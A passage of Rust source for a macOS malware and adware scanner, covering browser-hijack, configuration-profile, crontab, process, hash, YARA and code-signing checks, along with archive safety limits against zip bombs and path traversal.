                .get("NewTabPageURL")
                .and_then(|v| v.as_string())
                .unwrap_or("");
            for (malware_id, re) in &homepage_rules {
                if !config.scan_pua && is_pua_malware_id(malware_id, &ruleset.malware) {
                    continue;
                }
                if (re.is_match(hp) || re.is_match(ntp)) && seen_paths.insert(saf_plist.clone()) {
                    let mut n = make_threat_node(&saf_plist, malware_id, 4096, &ctx.cancel);
                    n.removal_action = crate::core::RemovalAction::ManualOnly;
                    n.selected = crate::core::SelectionState::Deselected;
                    n.can_be_selected = false;
                    n.subtitle = Some(format!("Safari homepage/new-tab hijacked ({hp} {ntp})"));
                    findings.push(n);
                }
            }
        }
    }

    // 6. Configuration Profile rules (live macOS only via `/usr/bin/profiles list -output stdout-xml`)
    let prof_rules: Vec<(&str, Regex)> = active_rules
        .iter()
        .filter_map(|r| match r {
            MalwareRule::ConfigurationProfile {
                malware_id,
                name_regex,
            } if config.scan_pua || !is_pua_malware_id(malware_id, &ruleset.malware) => {
                Some((malware_id.as_str(), Regex::new(name_regex).ok()?))
            }
            _ => None,
        })
        .collect();
    if !prof_rules.is_empty()
        && !is_non_root_peer
        && ctx.home == crate::core::home_dir()
        && (config.include_ignored
            || !ctx.is_skipped(Path::new("/Library/Managed Preferences"), "malware"))
        && let Ok(stdout) = {
            let mut cmd = Command::new("/usr/bin/profiles");
            cmd.env_clear().args(["list", "-output", "stdout-xml"]);
            run_cmd_stdout_bounded_timeout(
                cmd,
                4 * 1024 * 1024,
                std::time::Duration::from_secs(10),
            )
        }
    {
        let stdout_txt = String::from_utf8_lossy(&stdout);
        for (mal_id, re) in &prof_rules {
            if re.is_match(&stdout_txt) {
                let mut n = make_threat_node(
                    Path::new("/Library/Managed Preferences"),
                    mal_id,
                    4096,
                    &ctx.cancel,
                );
                n.removal_action = crate::core::RemovalAction::ManualOnly;
                n.selected = crate::core::SelectionState::Deselected;
                n.can_be_selected = false;
                n.subtitle =
                    Some("Malicious MDM Configuration Profile (remove in System Settings)".into());
                findings.push(n);
            }
        }
    }

    // 7. Crontab persistence scanner
    scan_crontabs(
        ctx,
        &cron_rules,
        config.scan_pua,
        &ruleset.malware,
        peer_uid,
        &mut findings,
        &mut seen_paths,
    );

    // 8. Live Running Process scanner via libproc (host session only)
    if !is_non_root_peer && ctx.home == crate::core::home_dir() {
        let procs = list_running_processes();
        scan_process_entries(ctx, &procs, &compiled, &mut findings, &mut seen_paths);
    }

    if !config.scan_pua {
        findings.retain(|n| !is_pua_finding(n, &ruleset.malware));
    }

    wrap_group(
        ScanCategory::Malware,
        "malware_threats",
        "Malware & Adware Threats",
        findings,
    )
}

fn is_pua_malware_id(id: &str, malware: &BTreeMap<String, MalwareInfo>) -> bool {
    let Some(info) = malware.get(id) else {
        return false;
    };
    let kind = info.kind.to_ascii_lowercase();
    matches!(kind.as_str(), "pua" | "riskware")
}

/// True when a finding's malware ID maps to a PUA/adware/riskware family in the
/// shipped `Malware` table (`Type` column), which are only reported when
/// `scan_pua` is enabled (the Protected/Paranoid presets).
fn is_pua_finding(node: &ScanNode, malware: &BTreeMap<String, MalwareInfo>) -> bool {
    // malware_id is the first token of the subtitle ("Matched rule: <id>") or title.
    let id = node
        .subtitle
        .as_deref()
        .and_then(|s| s.strip_prefix("Matched rule: "))
        .map(|s| s.trim())
        .or_else(|| node.title.split(':').next())
        .unwrap_or("");
    is_pua_malware_id(id, malware)
}

/// Runs one headless RTP monitor cycle (optional FSEvents watch window + `scan_malware_with_config`),
/// writing deduplicated findings into `Alerts` in `StateDb`.
pub fn monitor_cycle(
    ctx: &ScanContext,
    watch_roots: &[PathBuf],
    ruleset: &MalwareRuleset,
    config: &MalwareScanConfig,
    db: &StateDb,
    watch_secs: f64,
) -> NocruftResult<Vec<SecurityAlert>> {
    let targets: Vec<PathBuf> = if watch_secs > 0.0 && !watch_roots.is_empty() {
        let existing: Vec<PathBuf> = watch_roots
            .iter()
            .filter(|r| r.exists())
            .cloned()
            .collect();
        if existing.is_empty() {
            return Ok(Vec::new());
        }
        let mut changed = Vec::new();
        if let Ok(events) = collect_fsevents_multi(&existing, watch_secs) {
            for (p, removed, _) in events {
                if !removed && p.exists() && !changed.contains(&p) {
                    changed.push(p);
                }
            }
        }
        changed
    } else {
        watch_roots.to_vec()
    };

    if targets.is_empty() {
        return Ok(Vec::new());
    }

    let mut new_alerts = Vec::new();
    if let Some(group) = scan_malware_with_config(ctx, &targets, ruleset, config, Some(db)) {
        for hit in group.children {
            let Some(ref p) = hit.path else { continue };
            let rule_id = hit
                .title
                .split(':')
                .next()
                .map(str::trim)
                .unwrap_or("Malware.Unknown");
            let detail = hit.subtitle.as_deref().unwrap_or(&hit.title);
            let family = ruleset.malware.get(rule_id);
            let severity = match family.map(|f| f.kind.to_ascii_lowercase()).as_deref() {
                Some("pua" | "adware" | "riskware") => "medium",
                Some("keylogger" | "spyware" | "stealer") => "critical",
                Some(_) => "high",
                None => "high",
            };
            if let Some(alert) = db.record_alert(rule_id, p, severity, detail)? {
                new_alerts.push(alert);
            }
        }
    }
    Ok(new_alerts)
}

struct ArchiveBudget {
    remaining_bytes: u64,
    remaining_entries: usize,
}

impl ArchiveBudget {
    fn from_config(config: &MalwareScanConfig) -> Self {
        Self {
            remaining_bytes: config.max_archive_total_uncompressed,
            remaining_entries: config.max_archive_extracted_files,
        }
    }

    fn consume(&mut self, bytes: u64, entries: usize) -> std::result::Result<(), &'static str> {
        if entries > self.remaining_entries {
            return Err("entry_limit_exceeded");
        }
        if bytes > self.remaining_bytes {
            return Err("uncompressed_limit_exceeded");
        }
        self.remaining_entries -= entries;
        self.remaining_bytes -= bytes;
        Ok(())
    }
}

fn read_plist_value_bounded(path: &Path, max_bytes: u64) -> Option<plist::Value> {
    let bytes = crate::fs_guard::read_file_bytes_bounded_nofollow(path, max_bytes).ok()?;
    plist::Value::from_reader(std::io::Cursor::new(&bytes)).ok()
}

fn read_plist_text_bounded(path: &Path, max_bytes: u64) -> Option<String> {
    let bytes = crate::fs_guard::read_file_bytes_bounded_nofollow(path, max_bytes).ok()?;
    if bytes.starts_with(b"bplist00") {
        let val = plist::Value::from_reader(std::io::Cursor::new(&bytes)).ok()?;
        let mut xml = Vec::new();
        val.to_writer_xml(&mut xml).ok()?;
        return Some(String::from_utf8_lossy(&xml).into_owned());
    }
    Some(String::from_utf8_lossy(&bytes).into_owned())
}

#[allow(clippy::too_many_arguments)]
fn scan_filesystem_roots(
    ctx: &ScanContext,
    roots: &[PathBuf],
    compiled: &CompiledRules<'_>,
    depth: usize,
    outer_container: Option<(&Path, u64, &Path, &Path)>,
    peer_allowed_roots: Option<&[PathBuf]>,
    cache_db: Option<&StateDb>,
    mut budget: Option<&mut ArchiveBudget>,
    findings: &mut Vec<ScanNode>,
    seen_paths: &mut HashSet<PathBuf>,
) -> bool {
    let config = compiled.config;
    let mut all_complete = true;
    for root in roots {
        if !root.exists() {
            continue;
        }
        let walker = walkdir::WalkDir::new(root)
            .follow_links(false)
            .follow_root_links(false)
            .into_iter()
            .filter_entry(|ent| {
                let p = ent.path();
                if config.include_ignored {
                    return true;
                }
                !ctx.is_skipped(p, "malware") && !is_default_excluded(p)
            });

        let mut scanned = 0usize;
        for ent in walker.flatten() {
            if ctx.cancel.is_cancelled() {
                all_complete = false;
                break;
            }
            if !ent.file_type().is_file() {
                continue;
            }
            let p = ent.path();
            scanned += 1;
            if scanned.is_multiple_of(512) {
                ctx.report_progress(
                    "Malware scan",
                    &p.file_name().unwrap_or_default().to_string_lossy(),
                    0.9,
                );
            }
            if !config.include_ignored && (ctx.is_skipped(p, "malware") || is_default_excluded(p)) {
                continue;
            }
            let Ok(meta) = ent.metadata() else { continue };
            let sz = meta.len();
            let mtime_ns = meta
                .mtime()
                .saturating_mul(1_000_000_000)
                .saturating_add(meta.mtime_nsec());
            let inode = meta.ino() as i64;

            if outer_container.is_none()
                && !config.include_ignored
                && let Some(db) = cache_db
                && db
                    .is_clean_cached(p, mtime_ns, sz as i64, inode, &compiled.rules_ver)
                    .unwrap_or(false)
            {
                continue;
            }

            let already_seen = seen_paths.contains(p);
            let Some(head) = read_file_head(p, 4096) else {
                continue;
            };
            let magic = classify_file_magic(p, &head);
            let (mut matched, read_ok) = evaluate_single_file(
                ctx,
                p,
                sz,
                magic,
                &head,
                compiled,
                outer_container,
                findings,
                seen_paths,
            );

            let mut container_complete = true;
            if !matched && depth < config.max_container_depth {
                let before_len = findings.len();
                let mut local_budget;
                let active_budget = match budget.as_deref_mut() {
                    Some(b) => b,
                    None => {
                        local_budget = ArchiveBudget::from_config(config);
                        &mut local_budget
                    }
                };
                container_complete = scan_container_if_enabled(
                    ctx,
                    p,
                    sz,
                    magic,
                    compiled,
                    depth,
                    outer_container,
                    peer_allowed_roots,
                    active_budget,
                    findings,
                    seen_paths,
                );
                if findings.len() > before_len {
                    matched = true;
                }
            }

            if outer_container.is_none()
                && !matched
                && read_ok
                && !already_seen
                && container_complete
                && !ctx.cancel.is_cancelled()
                && let Some(db) = cache_db
            {
                let _ = db.record_scan_cache(
                    p,
                    mtime_ns,
                    sz as i64,
                    inode,
                    &compiled.rules_ver,
                    "clean",
                );
            }
        }
    }
    all_complete
}

#[allow(clippy::too_many_arguments)]
fn evaluate_single_file(
    ctx: &ScanContext,
    p: &Path,
    sz: u64,
    magic: FileMagicKind,
    head: &[u8],
    compiled: &CompiledRules<'_>,
    outer_container: Option<(&Path, u64, &Path, &Path)>,
    findings: &mut Vec<ScanNode>,
    seen_paths: &mut HashSet<PathBuf>,
) -> (bool, bool) {
    let config = compiled.config;
    let mut read_ok = true;
    let report_path = outer_container.map(|(op, _, _, _)| op).unwrap_or(p);
    let report_sz = outer_container.map(|(_, osz, _, _)| osz).unwrap_or(sz);
    let logical_path = match outer_container {
        Some((_, _, extract_root, logical_root)) => p
            .strip_prefix(extract_root)
            .map(|rel| logical_root.join(rel))
            .unwrap_or_else(|_| logical_root.to_path_buf()),
        None => p.to_path_buf(),
    };
    let inner_note = outer_container.map(|_| {
        p.file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("member")
            .to_string()
    });

    let mut emit = |mal_id: &str, extra_sub: Option<String>| -> bool {
        if !config.scan_pua && is_pua_malware_id(mal_id, compiled.malware) {
            return false;
        }
        if !seen_paths.insert(report_path.to_path_buf()) {
            return false;
        }
        let mut node = make_threat_node(report_path, mal_id, report_sz, &ctx.cancel);
        let info_sub = compiled
            .malware
            .get(mal_id)
            .map(|m| format!("{} ({})", m.name, m.kind));
        if let Some(ref inner) = inner_note {
            node.subtitle = Some(format!("Inside container ({inner}): {mal_id}"));
        } else if let Some(sub) = extra_sub.or(info_sub) {
            node.subtitle = Some(sub);
        }
        findings.push(node);
        true
    };

    let mut cs_cache: Option<crate::fs_guard::CodeSignInfo> = None;
    let need_val = config.check_revocation || !compiled.ignored_team_ids.is_empty();
    let is_macho =
        magic == FileMagicKind::MachO || p.to_string_lossy().contains(".app/Contents/MacOS/");

    if let Some(cands) = compiled.hash_by_size.get(&sz) {
        match sha256_file(p) {
            Ok(digest) => {
                for (mal_id, expected) in cands {
                    if digest.eq_ignore_ascii_case(expected)
                        && !is_cs_team_ignored(
                            lazy_cs(
                                &mut cs_cache,
                                p,
                                is_macho,
                                need_val,
                                config.check_revocation,
                            ),
                            compiled.ignored_team_ids,
                        )
                        && emit(mal_id, None)
                    {
                        return (true, read_ok);
                    }
                }
            }
            Err(_) => {
                read_ok = false;
            }
        }
    }

    if is_macho && !compiled.section_hash.is_empty() {
        for malware_id in crate::section_hash::match_macho_sections(p, compiled.section_hash) {
            if !is_cs_team_ignored(
                lazy_cs(&mut cs_cache, p, true, need_val, config.check_revocation),
                compiled.ignored_team_ids,
            ) && emit(&malware_id, Some("Matched Mach-O section SHA-256".into()))
            {
                return (true, read_ok);
            }
        }
    }

    let fname = p
        .file_name()
        .map(|s| s.to_string_lossy())
        .unwrap_or_default();
    let mut cached_bytes: Option<Option<Vec<u8>>> = None;
    let mut cached_text: Option<Option<String>> = None;
    {
        let norm_p =
            crate::fs_guard::normalize_macos_aliases(&crate::core::absolute_lexical_path(&logical_path));
        let p_str = norm_p.to_string_lossy().to_ascii_lowercase();
        let mut rule_indices: Vec<usize> = Vec::new();
        if !compiled.path_rule_index.is_empty() {
            let mut end = p_str.len();
            loop {
                if end > 0
                    && let Some(idxs) = compiled.path_rule_index.get(&p_str[..end])
                {
                    rule_indices.extend(idxs.iter().copied());
                }
                match p_str[..end].rfind('/') {
                    Some(pos) if pos > 0 => end = pos,
                    _ => break,
                }
            }
        }
        rule_indices.extend(compiled.unrestricted_path_rules.iter().copied());
        rule_indices.sort_unstable();
        rule_indices.dedup();
        for idx in rule_indices {
            let rule = &compiled.path_rules[idx];
            let name_ok = rule
                .name_re
                .as_ref()
                .map(|re| re.is_match(&fname))
                .unwrap_or(true);
            if !name_ok {
                continue;
            }
            let content_ok = match &rule.content_re {
                None => true,
                Some(cre) => {
                    if sz > config.max_yara_file_size {
                        false
                    } else {
                        let txt = cached_text.get_or_insert_with(|| {
                            let raw = cached_bytes.get_or_insert_with(|| {
                                crate::fs_guard::read_file_bytes_bounded_nofollow(
                                    p,
                                    config.max_yara_file_size,
                                )
                                .ok()
                            });
                            if raw.is_none() {
                                read_ok = false;
                            }
                            raw.as_deref()
                                .map(|b| String::from_utf8_lossy(b).into_owned())
                        });
                        txt.as_deref().is_some_and(|s| cre.is_match(s))
                    }
                }
            };
            if content_ok
                && !is_cs_team_ignored(
                    lazy_cs(
                        &mut cs_cache,
                        p,
                        is_macho,
                        need_val,
                        config.check_revocation,
                    ),
                    compiled.ignored_team_ids,
                )
                && emit(rule.malware_id, None)
            {
                return (true, read_ok);
            }
        }
    }
    if sz <= config.max_yara_file_size {
        // Carry cached bytes into byte_rules / YARA phases so large files are read at most once.
        let ext_lower = p
            .extension()
            .and_then(|e| e.to_str())
            .map(|s| s.to_ascii_lowercase());
        let need_byte_scan = compiled.byte_rules.iter().any(|(_, req_ext, req_ft, _)| {
            req_ext
                .map(|r| Some(r.to_ascii_lowercase()) == ext_lower)
                .unwrap_or(true)
                && req_ft
                    .map(|t| t.eq_ignore_ascii_case(magic.as_str()))
                    .unwrap_or(true)
        });
        if need_byte_scan {
            let raw = cached_bytes.get_or_insert_with(|| {
                crate::fs_guard::read_file_bytes_bounded_nofollow(p, config.max_yara_file_size)
                    .ok()
            });
            if raw.is_none() {
                read_ok = false;
            }
            if let Some(bytes) = raw.as_deref() {
                for (mal_id, req_ext, req_ft, pat) in &compiled.byte_rules {
                    if let Some(re) = req_ext
                        && Some(re.to_ascii_lowercase()) != ext_lower
                    {
                        continue;
                    }
                    if let Some(ft) = req_ft
                        && !ft.eq_ignore_ascii_case(magic.as_str())
                    {
                        continue;
                    }
                    if match_byte_pattern(bytes, pat)
                        && !is_cs_team_ignored(
                            lazy_cs(
                                &mut cs_cache,
                                p,
                                is_macho,
                                need_val,
                                config.check_revocation,
                            ),
                            compiled.ignored_team_ids,
                        )
                        && emit(mal_id, None)
                    {
                        return (true, read_ok);
                    }
                }
            }
        }

        if let Some(engine) = compiled.yara {
            let categories = yara_categories_with_head(magic, p, head);
            if !categories.is_empty() {
                let raw = cached_bytes.get_or_insert_with(|| {
                    crate::fs_guard::read_file_bytes_bounded_nofollow(p, config.max_yara_file_size)
                        .ok()
                });
                if raw.is_none() {
                    read_ok = false;
                }
                if let Some(bytes) = raw.as_deref() {
                    let ext = ext_lower.as_deref().unwrap_or("");
                    for category in categories {
                        for mal_id in engine.scan_bytes(category, bytes, &logical_path, ext) {
                            if !is_cs_team_ignored(
                                lazy_cs(
                                    &mut cs_cache,
                                    p,
                                    is_macho,
                                    need_val,
                                    config.check_revocation,
                                ),
                                compiled.ignored_team_ids,
                            ) && emit(&mal_id, None)
                            {
                                return (true, read_ok);
                            }
                        }
                    }
                }
            }
        }
    }

    if (!compiled.banned_teams.is_empty() || config.check_revocation) && is_macho {
        let cs = lazy_cs(&mut cs_cache, p, true, need_val, config.check_revocation);
        if cs.revoked {
            return (
                emit(
                    "Malware.RevokedCertificate",
                    Some("Code signing certificate or notarization revoked".into()),
                ),
                read_ok,
            );
        }
        if let Some(tid) = cs.team_id.as_deref()
            && !is_cs_team_ignored(cs, compiled.ignored_team_ids)
        {
            for (mal_id, target_tid) in &compiled.banned_teams {
                if tid.eq_ignore_ascii_case(target_tid) && emit(mal_id, None) {
                    return (true, read_ok);
                }
            }
        }
    }

    (false, read_ok)
}

/// Precompiles a `MalwareRulePath.Path` entry into literal candidate targets.
/// The shipped database stores literal path prefixes (many with a trailing `/`),
/// so equality and directory-prefix matching are used after cleaning the
/// zero-width characters present in a handful of upstream rows.
fn compile_rule_path_targets(rule_path: &str, home: &Path) -> Vec<String> {
    let home = crate::core::absolute_lexical_path(home);
    let home = home.as_path();
    let cleaned: String = rule_path
        .chars()
        .filter(|c| !matches!(c, '\u{200b}' | '\u{200c}' | '\u{200d}' | '\u{feff}'))
        .collect();
    let cleaned = cleaned.trim();
    if cleaned.is_empty() {
        return Vec::new();
    }

    let mut candidates: Vec<PathBuf> = Vec::new();
    if let Some(rest) = cleaned.strip_prefix("~/") {
        candidates.push(home.join(rest));
    } else if let Some(rest) = cleaned.strip_prefix('~') {
        // Upstream has a few `~Library/...` rows; treat them as home-relative.
        candidates.push(home.join(rest.trim_start_matches('/')));
    } else if cleaned.starts_with('/') {
        candidates.push(PathBuf::from(cleaned));
    } else {
        candidates.push(home.join(cleaned));
        candidates.push(Path::new("/").join(cleaned));
    }

    candidates
        .into_iter()
        .map(|target| {
            let norm = crate::fs_guard::normalize_macos_aliases(&target);
            let mut t = norm.to_string_lossy().to_ascii_lowercase();
            while t.len() > 1 && t.ends_with('/') {
                t.pop();
            }
            t
        })
        .filter(|t| !t.is_empty())
        .collect()
}

/// YARA namespaces relevant for a file, mirroring `FileTypesYara`.
#[cfg(test)]
pub(crate) fn yara_categories(magic: FileMagicKind, path: &Path) -> Vec<&'static str> {
    yara_categories_with_head(magic, path, &[])
}

pub(crate) fn yara_categories_with_head(
    magic: FileMagicKind,
    path: &Path,
    head: &[u8],
) -> Vec<&'static str> {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase());
    match magic {
        FileMagicKind::MachO => {
            if matches!(
                ext.as_deref(),
                Some("dylib" | "so" | "bundle" | "framework")
            ) || is_thin_macho_dylib(head)
            {
                vec!["macho_dylib"]
            } else {
                vec!["macho"]
            }
        }
        FileMagicKind::Script => match ext.as_deref() {
            Some("py" | "pyw") => vec!["python"],
            Some("pl" | "pm") => vec!["perl"],
            Some("scpt" | "applescript") => vec!["apple_script"],
            Some("js" | "mjs" | "cjs" | "jsx") => vec!["java_script"],
            Some("sh" | "zsh" | "command") => vec!["shell"],
            _ => shebang_category(head).map(|c| vec![c]).unwrap_or_else(|| vec!["shell"]),
        },
        FileMagicKind::Plist => vec!["plist"],
        FileMagicKind::Other => {
            if path.file_name().and_then(|s| s.to_str()) == Some("Assets.car") {
                vec!["assets"]
            } else {
                Vec::new()
            }
        }
        _ => Vec::new(),
    }
}

fn is_thin_macho_dylib(head: &[u8]) -> bool {
    if head.len() < 16 {
        return false;
    }
    const MH_DYLIB: u32 = 6;
    let m = [head[0], head[1], head[2], head[3]];
    let ft = if m == [0xCE, 0xFA, 0xED, 0xFE] || m == [0xCF, 0xFA, 0xED, 0xFE] {
        u32::from_le_bytes([head[12], head[13], head[14], head[15]])
    } else if m == [0xFE, 0xED, 0xFA, 0xCE] || m == [0xFE, 0xED, 0xFA, 0xCF] {
        u32::from_be_bytes([head[12], head[13], head[14], head[15]])
    } else {
        return false;
    };
    ft == MH_DYLIB
}

fn shebang_category(head: &[u8]) -> Option<&'static str> {
    if !head.starts_with(b"#!") {
        return None;
    }
    let first_line = head.split(|&b| b == b'\n').next().unwrap_or(&[]);
    let line = String::from_utf8_lossy(first_line).to_ascii_lowercase();
    if line.contains("python") {
        Some("python")
    } else if line.contains("perl") {
        Some("perl")
    } else if line.contains("osascript") {
        Some("apple_script")
    } else if line.contains("node") || line.contains("deno") {
        Some("java_script")
    } else {
        Some("shell")
    }
}

/// Optional `ContentsRegex` filter for Chromium extension rules. Reads a
/// bounded set of small text files inside the extension directory.
fn chrome_extension_contents_match(dir: &Path, content_re: Option<&Regex>) -> bool {
    let Some(re) = content_re else {
        return true;
    };
    let mut checked = 0usize;
    for ent in walkdir::WalkDir::new(dir)
        .max_depth(3)
        .follow_links(false)
        .into_iter()
        .flatten()
    {
        if checked >= 50 {
            break;
        }
        if !ent.file_type().is_file() {
            continue;
        }
        let Ok(meta) = ent.metadata() else { continue };
        if meta.len() > 256 * 1024 {
            continue;
        }
        if let Ok(bytes) = crate::fs_guard::read_file_bytes_bounded_nofollow(ent.path(), 256 * 1024) {
            checked += 1;
            if re.is_match(&String::from_utf8_lossy(&bytes)) {
                return true;
            }
        }
    }
    false
}

struct DmgMountGuard(PathBuf);

impl Drop for DmgMountGuard {
    fn drop(&mut self) {
        let _ = Command::new("/usr/bin/hdiutil")
            .args(["detach", "-force"])
            .arg(&self.0)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
    }
}

fn is_unsafe_archive_member(name: &str) -> bool {
    name.starts_with('/')
        || name.contains('\\')
        || name.bytes().any(|b| b < 0x20 || b == 0x7f)
        || name.split('/').any(|c| c == "..")
}

/// Validates ZIP/TAR listing against `ArchiveUnpackerConfiguration` zip-bomb caps before extracting.
pub fn check_archive_limits(
    path: &Path,
    magic: FileMagicKind,
    compressed_bytes: u64,
    config: &MalwareScanConfig,
) -> std::result::Result<(), &'static str> {
    let mut budget = ArchiveBudget::from_config(config);
    check_archive_limits_with_budget(path, magic, compressed_bytes, config, &mut budget)?;
    Ok(())
}

pub fn run_cmd_stdout_bounded_timeout(
    mut cmd: Command,
    max_stdout_bytes: u64,
    timeout: std::time::Duration,
) -> std::result::Result<Vec<u8>, &'static str> {
    use std::os::unix::process::CommandExt;
    unsafe {
        cmd.pre_exec(|| {
            let _ = libc::setpgid(0, 0);
            Ok(())
        });
    }
    let mut child = cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .map_err(|_| "cmd_unavailable")?;
    let pid = child.id() as libc::pid_t;
    let stdout = child.stdout.take().ok_or("cmd_list_failed")?;
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = stdout.take(max_stdout_bytes + 1).read_to_end(&mut buf);
        let _ = tx.send(buf);
    });
    let kill_group = |child: &mut std::process::Child| {
        if pid > 0 {
            unsafe {
                libc::kill(-pid, libc::SIGKILL);
            }
        }
        let _ = child.kill();
        let _ = child.wait();
    };
    let deadline = std::time::Instant::now() + timeout;
    let status = loop {
        match child.try_wait() {
            Ok(Some(st)) => break st,
            Ok(None) => {
                if std::time::Instant::now() >= deadline {
                    kill_group(&mut child);
                    return Err("timeout_exceeded");
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
            Err(_) => {
                kill_group(&mut child);
                return Err("cmd_list_failed");
            }
        }
    };
    let stdout_buf = match rx.recv_timeout(std::time::Duration::from_secs(2)) {
        Ok(buf) => buf,
        Err(_) => {
            if pid > 0 {
                unsafe {
                    libc::kill(-pid, libc::SIGKILL);
                }
            }
            return Err("timeout_exceeded");
        }
    };
    if stdout_buf.len() as u64 > max_stdout_bytes {
        return Err("entry_limit_exceeded");
    }
    if !status.success() {
        return Err("cmd_list_failed");
    }
    Ok(stdout_buf)
}

fn check_archive_limits_with_budget(
    path: &Path,
    magic: FileMagicKind,
    compressed_bytes: u64,
    config: &MalwareScanConfig,
    budget: &mut ArchiveBudget,
) -> std::result::Result<(u64, usize), &'static str> {
    if compressed_bytes > config.max_archive_file_size {
        return Err("archive_exceeds_max_file_size");
    }

    let mut total_uncompressed: u64 = 0;
    let mut entry_count: usize = 0;
    const MAX_LIST_STDOUT: u64 = 8 * 1024 * 1024;
    const LIST_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(30);

    match magic {
        FileMagicKind::ZipArchive | FileMagicKind::TarArchive => {
            // macOS `bsdtar --numeric-owner -tvf` supports both ZIP and TAR, exposing POSIX
            // modes, symlinks, hardlinks, and device nodes in one bounded, timed path.
            let mut cmd = Command::new("/usr/bin/bsdtar");
            cmd.args(["--numeric-owner", "-tvf"]).arg(path);
            let stdout_buf = run_cmd_stdout_bounded_timeout(cmd, MAX_LIST_STDOUT, LIST_TIMEOUT)?;
            for line in String::from_utf8_lossy(&stdout_buf).lines() {
                if line.trim().is_empty() {
                    continue;
                }
                let cols: Vec<&str> = line.split_whitespace().collect();
                if cols.len() < 9 {
                    return Err("bsdtar_list_failed");
                }
                let mode_ch = cols[0].as_bytes().first().copied();
                if matches!(mode_ch, Some(b'b' | b'c' | b'p')) {
                    return Err("path_traversal");
                }
                let len = cols[4].parse::<u64>().map_err(|_| "bsdtar_list_failed")?;
                let name = cols[8..].join(" ");
                match mode_ch {
                    Some(b'l') => {
                        if name.matches(" -> ").count() != 1 {
                            return Err("path_traversal");
                        }
                        let (lhs, rhs) = name.split_once(" -> ").unwrap();
                        if is_unsafe_archive_member(lhs) || is_unsafe_archive_member(rhs) {
                            return Err("path_traversal");
                        }
                    }
                    Some(b'h') => {
                        if name.matches(" link to ").count() != 1 {
                            return Err("path_traversal");
                        }
                        let (lhs, rhs) = name.split_once(" link to ").unwrap();
                        if is_unsafe_archive_member(lhs) || is_unsafe_archive_member(rhs) {
                            return Err("path_traversal");
                        }
                    }
                    _ => {
                        if is_unsafe_archive_member(&name) {
                            return Err("path_traversal");
                        }
                    }
                }
                entry_count += 1;
                total_uncompressed = total_uncompressed.saturating_add(len);
                if entry_count > budget.remaining_entries {
                    return Err("entry_limit_exceeded");
                }
                if total_uncompressed > budget.remaining_bytes {
                    return Err("uncompressed_limit_exceeded");
                }
            }
        }
        _ => return Err("not_an_archive"),
    }

    let ratio = (total_uncompressed as f64) / (compressed_bytes.max(1) as f64);
    if ratio > config.max_archive_compression_ratio {
        return Err("compression_ratio_exceeded");
    }
    budget.consume(total_uncompressed, entry_count)?;
    Ok((total_uncompressed, entry_count))
}

fn parse_pkg_info_xml(xml: &str) -> Option<(u64, usize)> {
    use quick_xml::events::Event;
    use quick_xml::Reader;
    let mut reader = Reader::from_str(xml);
    let mut buf = Vec::new();
    let mut install_kb: Option<u64> = None;
    let mut num_files: Option<u64> = None;

    let mut read_attrs = |e: &quick_xml::events::BytesStart<'_>| -> bool {
        let tag = e.name();
        let is_info = tag.as_ref() == b"pkg-info" || tag.as_ref() == b"payload";
        if !is_info {
            return true;
        }
        for attr in e.attributes() {
            let Ok(attr) = attr else { return false };
            let key = attr.key.as_ref();
            let Ok(val) = attr.unescape_value() else {
                return false;
            };
            if key == b"installKBytes" {
                let Ok(kb) = val.trim().parse::<u64>() else {
                    return false;
                };
                install_kb = Some(install_kb.unwrap_or(0).saturating_add(kb));
            } else if key == b"numberOfFiles" {
                let Ok(n) = val.trim().parse::<u64>() else {
                    return false;
                };
                num_files = Some(num_files.unwrap_or(0).saturating_add(n));
            }
        }
        true
    };

    loop {
        match reader.read_event_into(&mut buf) {
            Ok(Event::Start(ref e)) | Ok(Event::Empty(ref e)) => {
                if !read_attrs(e) {
                    return None;
                }
            }
            Ok(Event::Eof) => break,
            Err(_) => return None,
            _ => {}
        }
        buf.clear();
    }

    let kb = install_kb?;
    Some((kb.saturating_mul(1024), num_files.unwrap_or(0) as usize))
}

fn pkg_metadata_within_budget(
    meta_dir: &Path,
    compressed_bytes: u64,
    config: &MalwareScanConfig,
    budget: &ArchiveBudget,
) -> bool {
    let mut declared_bytes: u64 = 0;
    let mut declared_files: usize = 0;
    let mut saw_valid_info = false;
    for ent in walkdir::WalkDir::new(meta_dir)
        .follow_links(false)
        .into_iter()
        .flatten()
    {
        if !ent.file_type().is_file() || ent.file_name() != "PackageInfo" {
            continue;
        }
        let Ok(raw) = crate::fs_guard::read_file_bytes_bounded_nofollow(ent.path(), 4 * 1024 * 1024)
        else {
            return false;
        };
        let Ok(xml) = String::from_utf8(raw) else {
            return false;
        };
        let Some((bytes, files)) = parse_pkg_info_xml(&xml) else {
            return false;
        };
        saw_valid_info = true;
        declared_bytes = declared_bytes.saturating_add(bytes);
        declared_files = declared_files.saturating_add(files);
    }
    if !saw_valid_info {
        return false;
    }
    if declared_files > budget.remaining_entries || declared_bytes > budget.remaining_bytes {
        return false;
    }
    let ratio = (declared_bytes as f64) / (compressed_bytes.max(1) as f64);
    ratio <= config.max_archive_compression_ratio
}

fn dir_totals(dir: &Path, max_bytes: u64, max_entries: usize) -> Option<(u64, usize)> {
    let mut bytes = 0u64;
    let mut entries = 0usize;
    for ent in walkdir::WalkDir::new(dir)
        .follow_links(false)
        .into_iter()
        .flatten()
    {
        if ent.path() == dir {
            continue;
        }
        entries += 1;
        if ent.file_type().is_file() {
            bytes = bytes.saturating_add(ent.metadata().map(|m| m.len()).unwrap_or(0));
        }
        if entries > max_entries || bytes > max_bytes {
            return None;
        }
    }
    Some((bytes, entries))
}

fn dir_within_budget(dir: &Path, budget: &mut ArchiveBudget) -> bool {
    let Some((bytes, entries)) = dir_totals(dir, budget.remaining_bytes, budget.remaining_entries)
    else {
        return false;
    };
    budget.consume(bytes, entries).is_ok()
}

fn run_cmd_extract_bounded(
    mut cmd: Command,
    dest_dir: &Path,
    max_bytes: u64,
    max_entries: usize,
    timeout: std::time::Duration,
) -> Option<(u64, usize)> {
    use std::os::unix::process::CommandExt;
    cmd.stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    let fsize_cap = max_bytes.max(1);
    unsafe {
